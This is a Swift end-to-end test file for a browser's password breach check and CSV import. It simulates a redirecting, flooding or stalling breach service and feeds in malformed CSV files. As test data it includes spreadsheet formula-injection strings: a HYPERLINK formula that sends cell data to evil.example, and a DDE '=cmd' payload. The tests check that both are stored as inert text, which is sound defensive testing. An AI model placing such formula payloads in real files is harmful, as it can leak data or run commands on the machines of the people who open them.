//
//  PasswordSecurityQAE2ETests.swift
//  Aere BrowserE2ETests
//
//  (Security round 2026-12-10, QA) An adversarial user against Password Check and Import: closing the card mid-check,
//  deleting a profile mid-check, a range service that redirects / floods / stalls, a preview that went stale while the
//  card stayed open, a file whose quote never ends, a closed card mid-import, cells that look like spreadsheet formulas.
//

@testable import Aere_Browser
import AppKit
import Foundation
import XCTest

@MainActor
final class PasswordSecurityQAE2ETests: AereE2ETestCase {
    override func tearDownWithError() throws {
        PwnedPasswords.setBaseForTests(nil)
        PasswordImport.resetForTests()
        try super.tearDownWithError()
    }

    private let breached = "Tr0ub4dor&3-shop"

    /// Re-registers the range route of `password`'s prefix with `response`.
    private func serve(_ password: String, _ response: LocalHTTPFixtureServer.HTTPResponse) {
        fixtureServer.registerRoute("/hibp/range/\(Self.pwSHA1(password).prefix(5))") { _ in response }
    }

    private func slowRange(for password: String, delay: TimeInterval) {
        let suffix = Self.pwSHA1(password).dropFirst(5)
        serve(password, .init(contentType: "text/plain", body: Data("\(suffix):77\r\n".utf8), delay: delay))
    }

    // MARK: Mid-check interruptions

    func testACheckSurvivesTheCardClosingAndAProfileDeletedMidCheckGetsNothingBack() async throws {
        let window = relaunchSession(storageID: nil, arguments: ["-AppleInterfaceStyle", "Light"])
        let manager = try pwManager
        let personal = try browser.currentSpace.profileID
        pwServeRanges(breached: [breached: 5], all: [breached])
        try await pwSave("shopper", breached, origin: "https://shop.example")
        slowRange(for: breached, delay: 1.5)

        // Press Check, close the card at once, open it again while the service still holds the answer.
        var card = try await pwOpenPasswordsCard(in: window)
        let before = manager.health.completedChecks
        try pwPress("aere.passwordsCheckButton", in: window)
        try browser.dismissOverlay()
        card = try await pwOpenPasswordsCard(in: window)
        let busy = await waitUntil { card.healthReport.isChecking }
        XCTAssertTrue(busy, "A new card sees the check in progress")
        XCTAssertFalse(card.checkButton.isEnabled, "and can't start a second one")
        let finished = await waitUntil(timeout: 15) { manager.health.completedChecks > before }
        XCTAssertTrue(finished)
        let marked = await waitUntil { self.pwMarkers(card)["shopper@shop.example"] == "compromised" }
        XCTAssertTrue(marked, "The result reaches the reopened card: \(pwMarkers(card))")
        XCTAssertTrue(card.checkButton.isEnabled)
        try browser.dismissOverlay()

        // A profile deleted while its check waits for the service: its marks and last-check time never come back.
        let (work, space) = try makeWorkSpace(in: try browser)
        try await pwSave("worker", breached, origin: "https://shop.example", profileID: work.id)
        let inFlight = Task { @MainActor in await manager.checkPasswords(profileID: work.id) }
        let started = await waitUntil { manager.health.profiles[work.id]?.isChecking == true }
        XCTAssertTrue(started)
        try browser.switchToSpace(try XCTUnwrap(browser.workspace.spaces.first { $0.profileID == personal }).id)
        try browser.workspace.deleteProfile(work.id)
        _ = space
        let ok = await inFlight.value
        XCTAssertFalse(ok, "The check of a deleted profile reports nothing")
        XCTAssertTrue(AereSettings.shared.passwordCompromisedMarks(profileID: work.id).isEmpty, "No marks of a deleted profile")
        XCTAssertNil(AereSettings.shared.passwordLastCheck(profileID: work.id))
        XCTAssertNil(manager.health.profiles[work.id])
        XCTAssertEqual(AereSettings.shared.passwordCompromisedMarks(profileID: personal).count, 1, "The other profile keeps its own")
    }

    // MARK: A hostile range service

    func testARedirectingFloodingOrStallingServiceFailsTheWholeCheckAndNothingIsMarked() async throws {
        _ = relaunchSession(storageID: nil, arguments: ["-AppleInterfaceStyle", "Light"])
        let manager = try pwManager
        let profileID = try browser.currentSpace.profileID
        pwServeRanges(breached: [breached: 5], all: [breached])
        try await pwSave("shopper", breached, origin: "https://shop.example")
        func check() async -> String? {
            fixtureServer.clearRequests()
            let ok = await manager.checkPasswords(profileID: profileID)
            XCTAssertFalse(ok)
            return manager.health.profiles[profileID]?.lastError
        }

        // A redirect to a "tracker" is never followed.
        serve(breached, .init(statusCode: 302, statusText: "Found", headers: ["Location": "/evil/collect"], body: Data()))
        fixtureServer.registerRoute("/evil/collect") { _ in .html("evil") }
        var error = await check()
        XCTAssertEqual(error, "the service answered 302")
        XCTAssertEqual(fixtureServer.requestCount(matchingPath: "/evil/collect"), 0, "Redirects are refused")

        // Over a MiB of "range lines": refused, not read to the end.
        let suffix = Self.pwSHA1(breached).dropFirst(5)
        let line = "\(suffix):1\r\n"
        let flood = String(repeating: line, count: (1 << 20) / line.utf8.count + 50)
        serve(breached, .init(contentType: "text/plain", body: Data(flood.utf8)))
        error = await check()
        XCTAssertEqual(error, "the service's answer wasn't readable")

        // One good line then garbage: all or nothing.
        serve(breached, .init(contentType: "text/plain", body: Data("\(suffix):9\r\nnot a line\r\n".utf8)))
        error = await check()
        XCTAssertEqual(error, "the service's answer wasn't readable")
        XCTAssertTrue(AereSettings.shared.passwordCompromisedMarks(profileID: profileID).isEmpty)

        // A service that never answers: the 10 s timeout.
        slowRange(for: breached, delay: 14)
        let started = Date()
        error = await check()
        XCTAssertEqual(error, "the check timed out")
        XCTAssertLessThan(Date().timeIntervalSince(started), 13)
        XCTAssertFalse(manager.health.profiles[profileID]?.isChecking ?? true, "The check is over, the button can be pressed again")
        XCTAssertTrue(AereSettings.shared.passwordCompromisedMarks(profileID: profileID).isEmpty)
        XCTAssertEqual(AereSettings.shared.passwordLastCheck(profileID: profileID), nil)
    }

    // MARK: Import

    private func write(_ text: String, named name: String, in folder: URL) throws -> URL {
        let url = folder.appending(path: name)
        try Data(text.utf8).write(to: url)
        return url
    }

    private func openPreview(_ url: URL, in window: NSWindow) async throws -> PasswordImportCard {
        PasswordImport.openPanelResponder = { url }
        PasswordImport.perform(in: try browser)
        _ = await waitUntil(timeout: 10) { self.driver.findView(identifier: "aere.passwordImportCard", in: window) != nil }
        return try XCTUnwrap(driver.findView(identifier: "aere.passwordImportCard", in: window) as? PasswordImportCard)
    }

    func testAStalePreviewNeverOverwritesFormulaCellsStayTextAndAnUnendingQuoteIsRefused() async throws {
        let window = relaunchSession(storageID: nil, arguments: ["-AppleInterfaceStyle", "Light"])
        let manager = try pwManager
        let folder = try pwTempFolder()
        let profileID = try browser.currentSpace.profileID
        let formulaUser = "=HYPERLINK(\"http://evil.example/?x=\"&A1,\"click\")"
        let formulaPass = "=cmd|' /C calc'!A0"
        let text = "url,username,password\n"
            + "https://shop.example,alice,Csv-Pass-1!\n"
            + "https://formula.example,\"\(formulaUser.replacingOccurrences(of: "\"", with: "\"\""))\",\"\(formulaPass)\"\n"
            + "https://third.example,carol,Csv-Pass-3!\n"
        let url = try write(text, named: "stale.csv", in: folder)

        // The preview says three new; while it is open the user saves a different password for alice elsewhere.
        let card = try await openPreview(url, in: window)
        XCTAssertEqual(card.countsLabel.accessibilityValue() as? String, "new=3,same=0,conflict=0,skipped=0")
        try await pwSave("alice", "Typed-By-Hand-9", origin: "https://shop.example")
        try pwPress("aere.passwordImportConfirm", in: window)
        let done = await waitUntil(timeout: 10) { card.result != nil }
        XCTAssertTrue(done)
        let result = try XCTUnwrap(card.result)
        XCTAssertEqual(result.added, 2)
        XCTAssertEqual(result.kept, 1, "The login saved meanwhile is kept, not overwritten by a stale 'new' row")
        let alice = try await pwStored("alice", origin: "https://shop.example")
        XCTAssertEqual(alice, "Typed-By-Hand-9")
        let formulaStored = try await pwStored(formulaUser, origin: "https://formula.example")
        XCTAssertEqual(formulaStored, formulaPass, "Formula-looking cells are stored as plain text, exactly")
        XCTAssertTrue(card.statusLabel.stringValue.contains("Kept 1 saved password"), card.statusLabel.stringValue)
        try pwPress("aere.passwordImportDone", in: window)

        // A quote that never closes would swallow every row after it: the file is refused.
        let before = await manager.logins(profileID: profileID).count
        let broken = try write("url,username,password\nhttps://a.example,u,\"P-1\nhttps://b.example,v,P-2\nhttps://c.example,w,P-3\n",
                               named: "broken.csv", in: folder)
        let notice = try await refusalNotice(for: broken, in: window)
        XCTAssertEqual(notice, PasswordCSVError.unterminatedQuote.message)
        let after = await manager.logins(profileID: profileID).count
        XCTAssertEqual(after, before, "Nothing imported")
        // A quote that closes right at the end of the file is fine.
        XCTAssertEqual(try PasswordCSV.entries(of: Data("url,username,password\nhttps://a.example,u,\"P-1\"".utf8)).first?.password, "P-1")
    }

    private func refusalNotice(for url: URL, in window: NSWindow) async throws -> String? {
        let manager = try pwManager
        let before = manager.events.count
        PasswordImport.openPanelResponder = { url }
        PasswordImport.perform(in: try browser)
        _ = await waitUntil(timeout: 10) { manager.events.dropFirst(before).contains { $0 == "import refused" || $0.hasPrefix("import planned") } }
        XCTAssertNil(driver.findView(identifier: "aere.passwordImportCard", in: window))
        return try browser.rootView.pageNotice.message
    }

    func testClosingTheCardRightAfterPressingImportStillFinishesTheWholeImport() async throws {
        let window = relaunchSession(storageID: nil, arguments: ["-AppleInterfaceStyle", "Dark"])
        let manager = try pwManager
        let folder = try pwTempFolder()
        let profileID = try browser.currentSpace.profileID
        var big = "url,username,password\n"
        for n in 0..<3_000 { big += "https://bulk\(n % 40).example,user\(n),Bulk-Pass-\(n)!z\n" }
        let card = try await openPreview(try write(big, named: "bulk.csv", in: folder), in: window)
        try pwPress("aere.passwordImportConfirm", in: window)
        card.cancelButton.performClick(nil) // Cancel while the import runs
        try browser.dismissOverlay()
        XCTAssertNil(driver.findView(identifier: "aere.passwordImportCard", in: window))
        let all = await waitUntil(timeout: 30) { manager.events.contains { $0.hasPrefix("imported new=3000") } }
        XCTAssertTrue(all, "\(manager.events.suffix(3))")
        let count = await manager.logins(profileID: profileID).count
        XCTAssertEqual(count, 3_000, "Whole import, no half state")
        XCTAssertFalse(manager.events.contains { $0.contains("Bulk-Pass") })
    }
}
